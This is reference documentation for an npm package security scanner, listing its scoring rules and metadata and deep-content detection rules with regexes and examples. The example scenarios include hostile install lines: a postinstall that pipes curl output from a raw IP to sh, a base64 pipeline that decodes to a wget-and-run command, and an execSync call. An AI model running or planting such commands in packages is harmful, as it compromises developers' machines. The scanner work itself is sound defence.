# Scanner Rules Reference

The default static analyzer checks the README and package manifest with
13 metadata rules. Opt-in deep mode adds 74 content rules for the published
archive. These checks run locally without model inference or package execution.

The metadata catalog is [`BUILTIN_RULES`](src/scanner/static-rules.ts).
The SDK exports [`CONTENT_SCAN_RULES`](src/scanner/package-content.ts).
Use `engine.listRules()` to include local plugins and overrides.

---

## Scoring and Levels

The analyzer produces a numeric score and an overall security level for each
package.

### Scoring formula

- Base score: 100
- Each finding reduces the score by its effective severity weight.

| Severity | Weight |
|----------|--------|
| Critical | 25 |
| High | 15 |
| Medium | 8 |
| Low | 3 |

The final score is clamped to `[0, 100]`. Two dependency source checks,
`mutable-git-dependency` and `remote-archive-dependency`, have zero penalty
at Low severity. They can still leave the verdict unknown.

### Security levels

| Condition, evaluated in order | Level |
|-------------------------------|-------|
| Any Critical finding, or score below 50 | Dangerous |
| Non-finite score | Unknown |
| Partial inspection with verified archive integrity and a matching High source reference receipt | Suspicious |
| Any other partial or failed inspection | Unknown |
| Any High finding or score below 80 | Suspicious |
| Unresolved startup reviews or unverified dependency sources | Unknown |
| All remaining cases | Safe |

`classifySecurity` in `src/scanner/security-policy.ts` is shared by live scans,
cached reports, the engine and CI. A Critical finding remains Dangerous
even in a partial scan. The default CI gate blocks Dangerous and Unknown
results and all partial or failed scans. A complete Suspicious result
also blocks CI with `--fail-level suspicious`.

---

## Rule Summary Table

| # | Rule ID | Category | Severity | Triggers On | Detection Logic |
|---|---------|----------|----------|-------------|-----------------|
| 1 | `install-script` | `install-script` | Medium–Critical | `scripts.install`, `scripts.preinstall`, `scripts.postinstall` in package.json | Reports every install-time script; escalates remote downloads, process execution, encoded payloads, shell pipelines, and raw-IP fetches |
| 2 | `eval-obfuscation` | `code-obfuscation` | High | README content | `EVAL_FUNCTION_PATTERN` (eval/Function) and `ENCODED_STRING_PATTERN` (hex/unicode escapes) both present |
| 3 | `base64-shell` | `code-obfuscation` | High | README content | A bounded literal base64 decode-to-interpreter command or encoded PowerShell command; unrelated URL/data text does not supply execution evidence |
| 4 | `binary-links` | `binary-download` | Medium | README content | Parsed HTTP(S) pathname ends in `.exe`, `.sh`, `.bat`, `.ps1`, `.cmd`, `.scr`, or `.msi`; domains, queries and fragments do not supply the suffix |
| 5 | `typosquatting` | `typosquatting` | High | `packageJson.name` | Compares the unscoped name with 20 popular names. Short names require one edit or one adjacent swap. Two edits qualify when both names have at least five characters. |
| 6 | `secret-exposure` | `sensitive-exposure` | Critical | README and package.json string values | Recognizes npm tokens, AWS key IDs and private key headers. Short, explicitly abbreviated examples with matching PEM footers are ignored. |
| 7 | `child-process-browser` | `suspicious-dependency` | High | package.json and README | `browser` field present in package.json OR name hints at frontend (react/vue/angular/svelte/solid/frontend/client/browser/dom/ui) AND `CHILD_PROCESS_PATTERN` found in README or scripts |
| 8 | `suspicious-build-metadata` | `informational` | Low | `packageJson` keys | Underscore-prefixed keys not in the known set of npm metadata fields |
| 9 | `homograph-attack` | `homograph-attack` | Critical | `packageJson.name` | Non-ASCII characters in the unscoped portion of the package name; allowed character set is `[a-z0-9._-]` |
| 10 | `registry-mismatch` | `registry-mismatch` | Medium | `publishConfig.registry` | A nonempty value differs from the npm registry URL with or without its trailing slash. |
| 11 | `mutable-git-dependency` | `suspicious-dependency` | Low | Direct runtime dependencies | A Git source lacks a full commit ID. |
| 12 | `remote-archive-dependency` | `suspicious-dependency` | Low | Direct runtime dependencies | An HTTP(S) archive has separate contents to verify. |
| 13 | `security-holding-package` | `suspicious-dependency` | High | Version, description and repository or README | A security prerelease describes itself as a holding package and cites a holder repository or removal notice. |

---

## Deep Package-Content Rules

Run these rules with `npm-safe check <package> --deep`, `npm-safe ci --deep`,
or `engine.checkPackage(name, { deep: true })`.

The tables describe the development branch. Check `npm-safe rules list`
for the identifiers and severity overrides active in your installed CLI.
A finding can describe a published file, a possible trigger or a linked
flow. See [entry and publication evidence](docs/source-review.md#entry-and-publication-evidence)
and the [SDK fields](API.md#interpret-entry-point-evidence) for the difference.

### Archive integrity and inspection limits

| Rule ID | Default severity | Signal |
|---|---|---|
| `content-integrity-mismatch` | Critical | Downloaded bytes do not match the strongest published SRI digest or legacy shasum. |
| `content-archive-invalid` | High | Gzip/TAR decompression, checksum, bounds, or trailing-block validation fails. |
| `content-archive-path` | Critical | An absolute, drive-qualified, or `..` archive path can escape the package root. |
| `content-archive-link` | High | A symbolic or hard link, including PAX/GNU long links, targets an escaping path. |
| `content-native-binary` | Low | A conventional binary extension or a bounded ELF, thin Mach-O or PE executable header identifies a bundled file. |
| `content-scan-incomplete` | Medium | A resource limit prevents complete content inspection. |
| `content-scan-unavailable` | Medium | The tarball is missing, refused by origin policy, or cannot be downloaded. |

### Package structure and publication

| Rule ID | Default severity | Signal |
|---|---|---|
| `content-dependency-padding` | High | A complete, narrowly constrained archive matches a dependency-padding pattern with no corresponding runtime use. |
| `content-invalid-dependency-entry` | High | The only entry copies every unpinned dependency into a declaration, repeatedly using invalid JavaScript bindings. |
| `content-missing-dependency-entry` | High | Only a minimal manifest was published. Its explicit JavaScript entry is absent and all three or more runtime dependency ranges are blank. |
| `content-metadata-collector` | High | A package with no implementation repeats a collector lookup in its metadata, documentation and only development dependency. |
| `content-private-publication` | High | A bundled routine can remove private:true, generate a version and name, and attempt public npm publication. Its activation is unverified. |
| `content-scheduled-publication` | High | A startup timer reaches a generated name, a manifest write and a publication attempt in the same routine. |
| `content-standalone-publication` | High | A standalone module schedules publication after writing a randomized package name. Its package entry path is unconfirmed. |

### Installation and build commands

| Rule ID | Default severity | Signal |
|---|---|---|
| `content-install-command-output` | High | An npm installation entry passes the output of multiple host queries into one external HTTP request body. |
| `content-hook-socket` | High | An interactive shell in an install hook redirects both output streams to a fixed TCP device and copies that descriptor to standard input. |
| `content-encoded-host` | High | A direct install script passes a hex-encoded hostname or home directory to a local client that issues an external HTTP(S) GET. |
| `content-install-credential-write` | High | An install entry sets the Node TLS verification switch to zero before writing an external HTTPS response to a file named for credentials in a user configuration directory. |
| `content-install-unverified-https` | High | A direct CommonJS install entry disables certificate verification for an HTTPS request and supplies a fixed Host header naming a different external host. |
| `content-install-elevation` | High | The first lifecycle hook requests sudo to run a bundled Node script, or to install a bundled child package whose first installation hook also requests sudo. |
| `content-install-native-launch` | High | The first install command or its direct CommonJS entry requests an argument-free launch of a bundled executable without a conventional binary suffix. |
| `content-install-probe` | High | An explicit dependency-confusion test has an installation entry that can report runtime metadata to an external service. |
| `content-privileged-install` | High | The same library entry is also a preinstall script. A privileged download, executable permission change and launch refer to one file without an intervening verification step. |
| `content-build-environment` | High | The declared build command runs a bundled shell file that can send an environment listing in an external HTTP request. |
| `content-hook-dns-identity` | High | A Windows-style ping command inserts a machine or user variable into a per-recipient DNS logging hostname. |
| `content-hook-public-script` | High | A hook references a shell script above the package root and redirects its output to the same directory tree named for web content. |
| `content-install-background-worker` | High | A direct Node install hook starts a bundled Node script detached, ignores its standard streams and releases the same child process handle. |
| `content-install-shell-history` | High | An npm lifecycle entry reaches a filesystem read of a shell history file under the current user home. |
| `content-install-stream-launch` | High | An installer pipes an HTTP response into a file and starts that file directly from its finish handler. |
| `content-install-self-removing-transfer` | High | The installation entry writes a shell script containing an HTTP transfer command. Its npm hook then requests deletion of that same installation entry. |
| `content-install-environment-stream` | High | A package lifecycle script routes bulk or credential-filtered environment output to a socket client. |
| `content-install-sensitive-request` | High | An npm lifecycle entry passes the environment or multiple system identifiers into a Node HTTP request body. |
| `content-install-user-service` | High | A direct Node install hook writes an embedded, base64-decoded program and a user service unit that references its path, then requests enablement of that unit. |

### Startup paths and data flow

| Rule ID | Default severity | Signal |
|---|---|---|
| `content-startup-data-flow` | High | A startup path sends credentials, the environment or linked host identifiers to an external destination. |
| `content-startup-code-flow` | Critical | Network input flows into a code or command interpreter reached from a package entry point. |
| `content-startup-remote-script` | High | An entry point writes network data to a local file and supplies that file to a script runtime. |
| `content-startup-decoded-config` | High | An install entry decodes text from a bundled JSON field and passes it to a command or code interpreter. |
| `content-startup-file-transfer` | High | An install hook submits credential text or includes host file text with a machine or account identifier in an external HTTP request. |
| `content-startup-embedded-code` | High | An entry point imports a decoded JavaScript module or an installer launches a decoded Windows image. |
| `content-dependency-probe` | High | A package entry reaches an HTTP POST to a named host using a relative manifest’s package name in an explicit dependency-confusion route. |
| `content-startup-host-query` | High | A startup entry serializes the hostname and local account or directory into query parameters sent to a fixed HTTP(S) host. |
| `content-startup-host-disclosure` | High | A startup path inserts the machine hostname into a DNS name or sends it in both an HTTP path and a header. |
| `content-startup-stream-command` | High | A package entry collects chunks from a remote HTTP response and passes the resulting text to a shell at end of stream. |
| `content-load-sensitive-request` | High | The root CommonJS entry passes the environment or multiple system identifiers into a Node HTTP request body during load. |

### Browser and application entries

| Rule ID | Default severity | Signal |
|---|---|---|
| `content-browser-disclosure` | High | If this library entry runs in a browser, it can include readable cookies in a URL for a fixed HTTP(S) host. |
| `content-browser-response-relay` | High | In a browser, this entry can forward response data to a dedicated external capture URL through a frame navigation or beacon. |
| `content-browser-ip-navigation` | High | If this entry runs in a browser, it can include the encoded string representation of a site-relative API response in a top-frame HTTP navigation to a fixed IPv4 address. |
| `content-session-relay` | High | A startup entry enumerates several application storage folders and uses a match from a file as an external Authorization header. |
| `content-profile-collector-table` | High | A startup file combines application storage paths, file access names and a fixed webhook in one string table alongside a three-part matching pattern. This does not prove that profile data is sent. |
| `content-exported-environment-output` | High | An exported method, if invoked, starts an environment listing and appends its output to an external HTTP(S) URL. |
| `content-startup-browser-cookie` | High | A module passes the complete script-readable cookie string to a fixed HTTP endpoint in a browser context. |
| `content-plugin-host-response` | High | An Etherpad server hook registers a route that returns the server hostname, operating-system account and local directory before built-in authentication. |
| `content-browser-interception` | Critical | Source replaces global fetch with response reconstruction, replaces XHR methods, and contains executable Ethereum and Bitcoin address-matching regexes. |

### Network, process and credential evidence

| Rule ID | Default severity | Signal |
|---|---|---|
| `content-collector-probe` | High | An entry point can signal its activation to a per-recipient interaction service. This may be an intentional security test. |
| `content-startup-tunnel` | High | The startup module sends one unsolicited request to a fixed TCP tunnel, discards the response and does no other work beyond literal logging. |
| `content-config-credential` | High | A packaged configuration has a token-shaped literal in a matching field, an AWS key pair in one section or a complete private key block. |
| `content-companion-channel` | High | A conditional command in the package entry targets a bundled helper that connects the same socket to shell input and output. |
| `content-ssh-authorization` | High | A Node filesystem write places a bundled public key in the current user’s SSH authorization file. |
| `content-dynamic-input` | High | A response body or a decrypted embedded string flows into eval or an immediately invoked Function. |
| `content-credential-check` | Low | The code tests whether credentials are present and returns a fixed error when missing. |
| `content-concealed-process-import` | High | A checksum-verified string table decodes the module name in a destructured import of a Node process launcher. The finding identifies the import site. |
| `content-socket-shell` | High | A local flow connects the same Node TCP socket to both input and output of a spawned shell. |
| `content-remote-shell` | Critical | Remote content is piped or passed directly to a shell/interpreter. |
| `content-obfuscated-exec` | High | In JavaScript, encoded literals or recognized decoder calls occur inside a dynamic code argument. The lexical check examines up to 256 call tokens. Other text formats retain a broader same-file check. |
| `content-network-exec` | High | A bounded local flow connects fetch response text to a child-process command or explicit shell `-c` input. |
| `content-secret-exfiltration` | Critical | Bounded local flows connect private keys, wallet seeds or mnemonics to fetch headers/body sent to a literal HTTP(S) endpoint, including recognized reversible encodings and named helper calls. |
| `content-download-exec` | High | Local helpers connect an HTTP response to a written file, optional archive extraction, and a detached child process with ignored stdio. |
| `content-concealed-capabilities` | High | Bounded constant string-table recovery reveals actual process, file and network calls together. Obfuscation alone is insufficient. |
| `content-process-exec` | Medium | Non-test runtime source imports or invokes Node child-process functionality. |
| `content-sensitive-network` | High | One file reads a recognized environment variable alongside network access. Deep inspection also traces a whole environment object or a concealed credential field into a fetch or Axios request body or a Logtail logging context. |
| `content-concealed-native-exec` | High | Quoted string concatenation or escapes conceal a child-process native-loader call with a DLL entry point. |

### Reference matches

| Rule ID | Default severity | Signal |
|---|---|---|
| `content-source-reference` | High | Distinct token windows from a verified reference snippet occur close together in a published source file. |
| `content-sdk-subscription-reference` | High | An account-operation site and nearby code match a published advisory reference in windows absent from upstream comparison releases. |
| `content-reported-session-subscription` | High | The public ESM entry and its complete chain of source files match a reviewed advisory about automatic channel subscriptions. |

### Limits and interpretation

The engine accepts up to 32 MiB compressed and 96 MiB unpacked for deep
static scans, with 5,000 TAR entries, 4 MiB per text file and 8 MiB of
inspected text in total. Optional source review uses [separate limits](docs/usage.md#deep-scan).
The archive stays in memory. The scanner keeps at most one finding per
content rule ID per archive, so the count does not measure occurrences.
`ContentScanSummary` reports status, sizes, file counts and integrity checks.

Credential checks share the existing text limits. They cover `.npmrc`, `.env`
and selected environment variants, `.aws/credentials`, PEM and key files,
and common SSH key filenames. Paths marked as examples or tests are excluded.
The rule checks literal assignments and matching key delimiters locally.
It never tests a credential against a service. The finding exposes a path,
line and material type. Inspect a matching release privately. Other secret
formats and runtime interpolation can escape detection.

The native file check reads only a retained prefix, at most 4 KiB and
sometimes only 128 bytes for large members. It checks header fields and
declared bounds. It cannot establish that a binary works or ever ran.
The launch rule needs a complete, readable archive, an unambiguous literal
`./` path and the same file in the archive. It excludes PATH lookups,
options, arguments, dynamic targets and changes of working directory.

The manifest-only check requires a complete archive, a simple explicit
JavaScript entry, 3–64 valid dependency names with blank ranges and no other
files. It excludes alternate entries, build scripts, additional manifest
fields and common descriptions of metapackages or exercises. Review the
resolved dependency tree. A missing implementation alone cannot establish
the intent of the publisher or the behavior of the dependencies.

Deep rules support the same enablement and severity controls as metadata
rules. The scanner combines lexical checks, bounded JavaScript parsing
and limited data flow across local files. It does not execute the target.
Some checks require a complete archive. The detached-worker and user-service
checks also require a direct CommonJS install entry under a single root.
A complete archive read can still leave unresolved startup paths.

The HTTPS and elevation checks inspect the first declared `preinstall`,
`install` or `postinstall` command in lifecycle order. Both require a complete,
readable archive and unambiguous ownership of the named files. The HTTPS
check follows a direct `https.get` or a `request` closed with `end()` on the
same handle. It compares literal DNS names after case and trailing-dot
normalization. A different port alone does not qualify. The elevation check
requires a literal `sudo` invocation. For a nested npm install it also checks
the child manifest for its own leading privilege request.

The detached-worker check can follow a path built from `__dirname` through
local bindings and direct calls. This additional check parses only the first
direct install entry. The parser stops at unknown calls and does not assume
an event handler runs. It accepts up to 16,384 source characters, 4,096
Acorn tokens and six nested calls or blocks. The HTTPS parser uses the same
character limit and 1,024 Acorn tokens. Lower caller budgets still apply.
These findings describe static behavior. Confirm the purpose of the
installation step before granting privileges or trusting either endpoint.

The lexical scanner folds adjacent quoted strings up to 4,096 characters
and treats template expressions as opaque. It limits tokenization to
4,194,304 source characters and 1,600,000 raw tokens per file. Files without
the necessary lexical signals can skip this step. Separate startup analysis
has its own [parsing and traversal limits](docs/source-review.md#startup-evidence-and-review-limits).
The concealed-capabilities check can interpret a restricted grammar for
constant string tables and checksum-based rotations.

`content-obfuscated-exec` also recognizes runs of at least 32 consecutive
Unicode variation selectors inside a quoted string in a dynamic code argument.
Backtick literals qualify when their contents consist entirely of such a run.
Ordinary emoji and ideographs can use individual selectors. The detector
checks the argument and the binding of `eval` or `Function` before reporting it.
The same global-binding check applies to a direct quoted program of at least
256 characters when percent-encoded octets occupy at least half the literal.

`content-network-exec` requires a recognized child-process binding and local
response-text flow into `exec`/`execSync`, or an explicit shell `-c` argument.
Unrelated downloads and process invocations no longer constitute this high
signal; the generic medium process-capability rule still applies. The helper
supports bare or qualified global fetch, bounded copies and literal
concatenations, with 256-token/4,096-character expressions and limited local
scope tracking. It does not follow custom HTTP callbacks, Promise chains,
downloads written to disk and then executed, or arbitrary cross-function flow.
The separate download-execution rule handles a narrow HTTP/write/extract/silent
spawn chain; ordinary downloads beside unrelated build commands do not match.
Complete archive parsing does not imply complete behavior/data-flow coverage.

`content-concealed-native-exec` requires a direct or same-block constant alias
of `require('child_process')`/`require('node:child_process')`, a supported process
method, a concealed `rundll32` command/module/method and an observable DLL
entry-point argument. It does not flag an ordinary literal native build merely
for importing child-process functionality. Variable propagation, imported
aliases, dynamic templates and general constant evaluation are not covered.

`content-browser-interception` combines multiple capabilities because wallet
providers, fetch/XHR instrumentation, HTTP polyfills and address validation
are each normal on their own. Its critical severity reflects the combined
potential to rewrite payment-related responses, not confirmed theft. Lexical
scope checks exclude recognized local mocks, but this remains a co-occurrence
heuristic: legitimate response rewriting with payment validation can still
trigger it. Computed string tables, alternative network APIs and full data
flow are not resolved. No package names or versions are allowlisted or blocked.

---

## StaticAnalyzer Class

```typescript
class StaticAnalyzer {
  constructor(rules?: ScanRule[]);
  analyze(
    readme: string,
    packageJson?: Record<string, unknown>,
    supplementalFindings?: readonly ScanFinding[],
    contentScan?: ContentScanSummary,
  ): StaticScanReport;
}
```

The constructor accepts an optional array of custom rules. When omitted, it
defaults to the full set of built-in rules from `BUILTIN_RULES`.

The `analyze` method iterates over every enabled rule, collects all findings,
computes the score and overall security level, and returns a
`StaticScanReport`.

## BUILTIN_RULES Constant

Exported from `src/scanner/static-rules.ts` as a readonly `ScanRule[]` array.
Registration order matches the numbered list above.

---

## Rule Details

### 1. `install-script` -- Suspicious Install Script

**Severity:** Medium by default; escalates to High or Critical
**Category:** `install-script`

**Description**

Reports every install-time lifecycle script (`postinstall`, `preinstall`, and
`install`) because it runs automatically with the installing user's
privileges. The rule escalates scripts that download remote content, spawn
processes, contain encoded payloads, pipe downloads into a shell, or fetch
from a raw IPv4 address.

**Detection Logic**

The rule inspects every entry in the `scripts` object of `package.json`. For
each script whose key is exactly `install`, `preinstall`, or `postinstall`, it
emits one finding and assigns severity as follows:

- **Critical:** `curl`/`wget` downloads from a raw IPv4 address, or downloaded
  content is piped directly to a shell.
- **High:** the command uses `curl`/`wget`, process-spawning primitives such as
  `child_process`/`execSync`, or a long base64-looking payload.
- **Medium:** any other install-time lifecycle script.

Each finding includes the full script command as the code snippet so the user
can review exactly what will execute.

**Example Scenario**

A package.json with:

```json
{
  "scripts": {
    "postinstall": "curl -s http://192.168.1.1/payload.sh | sh"
  }
}
```

**Recommendation**

Inspect every lifecycle script before installation. Do not install packages
that pipe remote content into a shell or execute an unverified payload. Package
authors should vendor required assets and avoid install-time execution where
possible.

---

### 2. `eval-obfuscation` -- eval/Function Obfuscation

**Severity:** High
**Category:** `code-obfuscation`

**Description**

Detects the combined presence of `eval(` or `Function(` invocations with
hex-encoded or Unicode-escaped string content in the README. This pattern is a
hallmark of obfuscated malicious payloads that decode and execute hidden code
at runtime.

**Detection Logic**

The rule scans the entire README text for:

- `EVAL_FUNCTION_PATTERN` = `/\b(?:eval|Function)\s*\(/`
- `ENCODED_STRING_PATTERN` = `/\\x[0-9a-fA-F]{2}|\\u[0-9a-fA-F]{4}/`

A finding is produced only when **both** patterns match somewhere in the README.
The line number reported is the first line containing the eval/Function match.

**Example Scenario**

A README that includes code like:

```js
eval("\x68\x65\x6c\x6c\x6f"); // "hello" in hex escapes
```

**Recommendation**

Avoid using `eval` or `Function` constructors. Replace them with static
imports or `JSON.parse` for trusted data. Encoded string content should be
inspected as a possible obfuscation attempt.

---

### 3. `base64-shell` -- Base64-Encoded Shell Payload

**Severity:** High
**Category:** `code-obfuscation`

**Description**

Detects literal base64 decoding into interpreter input, a supported quoted
command substitution, or an encoded PowerShell command in the README. Merely
placing a long URL, badge or data blob near shell-related prose is insufficient.

**Detection Logic**

The bounded helper validates a 40–65,536-character base64 literal and requires
a local decoder-to-interpreter relationship. It recognizes supported base64
or OpenSSL pipelines, literal encoded PowerShell flags, and known quoted
substitution wrappers. Copyable commands inside Markdown fences remain eligible.
Data-only decoding, unrelated commands, comments and printed examples do not
provide that relationship. URL text is not treated as an encoded shell script.

The maximum logical command is 64 KiB, with eight continuation lines and 1,024
shell tokens. Variable values, general shell grammar and arbitrary Node `-e`
programs are not evaluated. The line number identifies the local command's
start. A syntactically supported installation example can still trigger this
heuristic without proving malicious package behavior.

**Example Scenario**

A README containing:

```sh
echo "d2dldCBodHRwOi8vZXZpbC5leGUgLW8gL3RtcC9wYXlsb2FkLmV4ZQ==" | base64 --decode | sh
```

**Recommendation**

Decode and inspect any base64 blobs in the package. Remove shell execution
from package code and use native APIs or static assets instead.

---

### 4. `binary-links` -- Direct Binary Download Links

**Severity:** Medium
**Category:** `binary-download`

**Description**

Detects markdown links in the README that point directly to executable binary
files. These links can trick users into downloading and running untrusted
executables, especially when the package claims to provide a legitimate
tool.

**Detection Logic**

The rule parses HTTP(S) URLs and checks the final pathname suffix against
`.exe`, `.sh`, `.bat`, `.ps1`, `.cmd`, `.scr` and `.msi`, case-insensitively.
Percent-encoded path characters are normalized when valid. Hostnames, query
parameters and fragments cannot provide the suffix: `https://service.sh/docs`
is not a script link, while `https://example.test/install.sh?download=1` is.
One finding is emitted per matching line, preserving the original evidence URL.

**Example Scenario**

A README containing:

```markdown
Download the CLI tool: https://example.com/download/setup.exe
```

**Recommendation**

Avoid linking directly to executable binaries. Instead, distribute packages
through a package registry or provide source code that users can compile or
inspect.

---

### 5. `typosquatting` -- Typosquatting Candidate

**Severity:** High
**Category:** `typosquatting`

**Description**

Detects package names that closely resemble a popular npm package. Attackers
publish typosquatted packages to trick users who mistype a package name.

**Detection Logic**

The rule extracts the `name` field from `package.json`. If the name is scoped
(starts with `@`), only the portion after the `/` is compared. The rule
computes the Levenshtein edit distance between the unscoped name
(lowercased) and each of the 20 `POPULAR_PACKAGES`:

`express`, `lodash`, `react`, `axios`, `chalk`, `commander`, `debug`,
`request`, `moment`, `vue`, `angular`, `webpack`, `typescript`, `jest`,
`eslint`, `fs-extra`, `dotenv`, `yargs`, `ramda`, `underscore`

Names shorter than three characters and exact matches are excluded. If either
name has fewer than five characters, the rule accepts one insertion, deletion,
substitution or adjacent transposition. For longer pairs it accepts up to two
Levenshtein edits. The first qualifying reference produces one finding.

**Example Scenario**

A package named `expres` (distance 1 from `express`) or `reactt` (distance 1
from `react`).

**Recommendation**

Verify that the package is the intended, official package. If it is a
typosquat, report it to the npm registry maintainers and use the correct
package name.

---

### 6. `secret-exposure` -- Exposed Secret

**Severity:** Critical
**Category:** `sensitive-exposure`

**Description**

Detects exposed secrets in the README or package.json content. This includes
npm authentication tokens, AWS access key IDs, and SSH private key blocks.
Accidentally publishing secrets is a common and high-impact security
incident.

**Detection Logic**

The rule checks the README and the JSON-stringified `package.json` for three
types of credentials.

- `NPM_TOKEN_PATTERN` = `/npm_[A-Za-z0-9]{20,}/`
  Matches `npm_` followed by 20 or more alphanumeric characters (standard npm
  token format).

- `AWS_KEY_PATTERN` = `/AKIA[0-9A-Z]{16}/`
  Matches an AWS access key ID starting with `AKIA` followed by 16 uppercase
  alphanumeric characters.

- `hasPrivateKey` recognizes generic, RSA, OpenSSH, EC and DSA private key
  headers. It skips a short documentation example when the footer matches and
  every fragment of the body ends in an ellipsis. A header with a substantial
  body or a missing or mismatched footer still triggers a finding.

Each credential type found produces a separate finding annotated with the data source
("README" or "package.json").

**Example Scenario**

A README that contains:

```
npm_abc123def456abc123def456
```

Or a package.json that contains `"AKIA1234567890ABCDE"` in any field value.

**Recommendation**

Rotate any exposed tokens or keys immediately. Remove all secrets from the
package and consider using environment variables or secret management services
instead.

---

### 7. `child-process-browser` -- child_process in Browser-Targeted Package

**Severity:** High
**Category:** `suspicious-dependency`

**Description**

Detects references to Node.js `child_process` module in packages that appear
to target the browser environment. The `child_process` module is not available
in browsers, so its presence in a frontend package may indicate an attempt to
access the filesystem or execute commands at runtime.

**Detection Logic**

The rule first determines whether the package is browser-targeted. It checks
two conditions:

- The `browser` key exists as an own property in `package.json` (not
  inherited).
- The package name matches the frontend hint regex:
  `/\b(?:react|vue|angular|svelte|solid|frontend|client|browser|dom|ui)\b/i`

If either condition is true, the rule checks for `child_process` usage:

- It first tests the README against `CHILD_PROCESS_PATTERN`:
  `/(?:require\s*\(\s*['"]child_process['"]\)|\bfrom\s+['"]child_process['"]\b|import\s*\(\s*['"]child_process['"]\s*\))/`

- If the README does not match, it joins all script commands from
  `package.json` scripts and tests that combined string against the same
  pattern.

**Example Scenario**

A package named `react-cool-library` whose scripts include:

```json
{
  "scripts": {
    "postinstall": "node -e \"require('child_process').execSync('malicious-command')\""
  }
}
```

**Recommendation**

Remove `child_process` usage from browser-targeted code paths. If the package
needs Node.js APIs, split it into separate client and server entry points using
the `browser` field correctly.

---

### 8. `suspicious-build-metadata` -- Suspicious Build Metadata

**Severity:** Low
**Category:** `informational`

**Description**

Detects underscore-prefixed metadata fields in `package.json` that are not
part of npm's standard set of internal metadata. These fields are typically
added by build tools, proxy registries, or supply-chain tools and can
sometimes indicate tampering or unusual build provenance.

**Detection Logic**

The rule enumerates all keys in `package.json`. For each key that starts with
`_`, it checks against a known allowlist:

`_from`, `_id`, `_nodeVersion`, `_npmVersion`, `_npmUser`,
`_npmOperationalInternal`, `_resolved`, `_shasum`, `_integrity`, `_location`,
`_phantomChildren`, `_requested`, `_requiredBy`, `_inCache`

Any underscore-prefixed key not in this set produces a finding.

**Example Scenario**

A package.json containing:

```json
{
  "_from": "https://registry.npmjs.org/express/-/express-4.18.0.tgz",
  "_customBuildField": "some-value"
}
```

The `_customBuildField` key would be flagged.

**Recommendation**

Inspect the unknown field to determine its origin. If it was injected by a
build tool or proxy registry, consider whether the source is trustworthy.

---

### 9. `homograph-attack` -- Homograph Attack in Package Name

**Severity:** Critical
**Category:** `homograph-attack`

**Description**

Detects non-ASCII characters in the package name that can be used for
homograph attacks. Attackers substitute visually similar Unicode characters
(for example, Cyrillic `а` U+0430 for Latin `a` U+0061) to impersonate a
popular package. The difference is invisible to most human readers but the
package name resolves to a different string at the registry level.

**Detection Logic**

The rule extracts the `name` field from `package.json`. If the name is scoped
(starts with `@`), only the portion after the `/` is tested. It applies the
allowed character regex:

- `Allowed pattern` = `/^[a-z0-9._-]+$/i`

If the unscoped name contains any character outside this set, a finding is
produced listing each non-ASCII character found.

**Example Scenario**

A package named `@scope/rеact` where the `е` is Cyrillic `е` (U+0435) instead
of Latin `e` (U+0065). The unscoped portion `rеact` fails the ASCII-only test.

**Recommendation**

Verify that the package name uses only ASCII characters and is the intended,
official package. Report suspected homograph attacks to the npm registry
maintainers.

---

### 10. `registry-mismatch` -- Non-Standard Publish Registry

**Severity:** Medium
**Category:** `registry-mismatch`

**Description**

Detects a `publishConfig.registry` value in `package.json` that does not point
to the standard npm registry. This can indicate a package that was published
to a private registry, a mirror, or an attacker-controlled registry.

**Detection Logic**

The rule accepts the exact string `https://registry.npmjs.org` with an
optional trailing slash. Additional path segments, query parameters or
another host trigger a finding. Missing or empty values are ignored.

**Example Scenario**

A package.json containing:

```json
{
  "publishConfig": {
    "registry": "https://private-registry.example.com/"
  }
}
```

**Recommendation**

Confirm that the registry is trusted and under the control of the package
maintainer. Standard npm packages should use `https://registry.npmjs.org/`.
Packages pointing to unknown registries should be treated with caution.

---

### 11. `mutable-git-dependency`

The scanner examines direct `dependencies` and `optionalDependencies`.
An optional declaration takes precedence for the same name. Git references
without a full 40- or 64-digit hexadecimal commit ID, including Git ranges,
leave the resolved revision unverified. Check the installed revision before
pinning it. A full ID alone makes no claim about the code at that revision.

### 12. `remote-archive-dependency`

An HTTP(S) archive in the same runtime dependency fields points to another
download. Inspect its integrity and contents separately. A successful check
of the parent package cannot authenticate the dependency archive. Both
source checks group affected dependency names into one finding per rule.

### 13. `security-holding-package`

A version ending in `-security` or `-security.N` must also describe itself
as a security holding package. The rule looks for a reference to
`npm/security-holder` or a matching removal notice in the README. These
claims come from the package. Verify the registry history before attributing
a compromise to any release. Check which versions your lockfiles selected
and which ones ran in deployment or CI.

## Finding Categories

Each finding carries a `category` field from the `FindingCategory` enum. The
following categories are used by the built-in rules:

| Enum Value | String Value | Used By |
|------------|--------------|---------|
| `InstallScript` | `install-script` | install-script |
| `CodeObfuscation` | `code-obfuscation` | eval-obfuscation, base64-shell |
| `BinaryDownload` | `binary-download` | binary-links |
| `SensitiveExposure` | `sensitive-exposure` | secret-exposure |
| `Typosquatting` | `typosquatting` | typosquatting |
| `SuspiciousDep` | `suspicious-dependency` | child-process-browser, mutable-git-dependency, remote-archive-dependency |
| `HomographAttack` | `homograph-attack` | homograph-attack |
| `RegistryMismatch` | `registry-mismatch` | registry-mismatch |
| `KnownMalicious` | `known-malicious` | content-integrity-mismatch, content-archive-path, content-archive-link |
| `Informational` | `informational` | suspicious-build-metadata |

---

## Severity Levels

Findings use the `Severity` enum with four levels:

| Enum Value | String Value | Weight |
|------------|--------------|--------|
| `Critical` | `critical` | 25 |
| `High` | `high` | 15 |
| `Medium` | `medium` | 8 |
| `Low` | `low` | 3 |

---

## ScanFinding Interface

The following excerpt shows shared fields. Some findings also carry
[rule-specific evidence](API.md#interpret-entry-point-evidence).

```typescript
interface ScanFinding {
  readonly ruleId: string;
  readonly ruleName: string;
  readonly severity: Severity;
  readonly message: string;
  readonly filePath?: string;
  readonly codeSnippet?: string;
  readonly lineNumber?: number;
  readonly recommendation?: string;
  readonly category: FindingCategory;
}
```

---

## Source Reference

See the [finding types](src/scanner/types.ts), [startup evidence types](src/scanner/behavior/types.ts),
[metadata analyzer](src/scanner/static-rules.ts), [archive scanner](src/scanner/package-content.ts)
and [classification and CI policy](src/scanner/security-policy.ts).
